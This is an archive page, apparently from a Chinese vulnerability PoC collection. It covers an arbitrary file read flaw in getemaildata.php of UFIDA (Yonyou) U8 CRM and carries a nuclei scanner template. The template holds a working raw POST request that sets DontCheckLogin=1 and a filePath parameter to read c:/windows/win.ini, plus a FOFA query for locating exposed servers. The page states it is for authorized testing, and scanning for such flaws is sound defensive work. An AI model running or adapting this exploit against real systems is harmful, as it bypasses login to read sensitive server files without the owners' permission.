---
title: 'yonyou-u8-crm-lfi: UFIDA U8 CRM getemaildata.php - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: UFIDA U8 CRM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-lfi.yaml
biupoc_url: https://poc.biu.life/ti/IvrbFPPfoREwOdFJ02CafYhzV2Ka7o6Q_Isbp4TJp4D68JQMMFDARG-6zjoZKsIGASPxE_0dai8amqLMlo10i5LdkC1_TlCx2-6TXuxgCGly6BvYSb9-DDOKADObBA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-lfi.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/fliggyaa/fscanpoc
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-fileupload.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-crm-help-php-lfi.yaml
---

# yonyou-u8-crm-lfi: UFIDA U8 CRM getemaildata.php - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IvrbFPPfoREwOdFJ02CafYhzV2Ka7o6Q_Isbp4TJp4D68JQMMFDARG-6zjoZKsIGASPxE_0dai8amqLMlo10i5LdkC1_TlCx2-6TXuxgCGly6BvYSb9-DDOKADObBA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：UFIDA U8 CRM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in getemaildata.php of UFIDA U8 CRM customer relationship management system. An attacker can obtain sensitive files in the server through the vulnerability.

## PoC

```yaml
id: yonyou-u8-crm-lfi

info:
  name: UFIDA U8 CRM getemaildata.php - Arbitrary File Read
  author: SleepingBag945
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in getemaildata.php of UFIDA U8 CRM customer relationship management system. An attacker can obtain sensitive files in the server through the vulnerability.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20U8%20CRM%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20getemaildata.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="用友U8CRM"
  tags: yonyou,u8-crm,lfi,vuln

http:
  - raw:
      - |
        POST /ajax/getemaildata.php?DontCheckLogin=1&filePath=c:/windows/win.ini HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

    matchers:
      - type: dsl
        dsl:
          - 'status_code_1 == 200'
          - 'contains(body_1,"bit app support") && contains(body_1,"extensions") && contains(body_1,"fonts")'
        condition: and
# digest: 4b0a0048304602210083495d42fe4263c8362cf6a21d9d80f6fd9c1830fc500ce012229005ae3ac9470221009a82102e98b342e51b2c771d84f24e5effddf845e34c1dc0bf1dcc3c898cf04d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-u8-crm-lfi-ufida-u8-crm-getemaildata-php-arbitrary-file-read.yaml`](../../pocs/2025/2025_yonyou-u8-crm-lfi-ufida-u8-crm-getemaildata-php-arbitrary-file-read.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-lfi.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/fliggyaa/fscanpoc
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-fileupload.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-crm-help-php-lfi.yaml
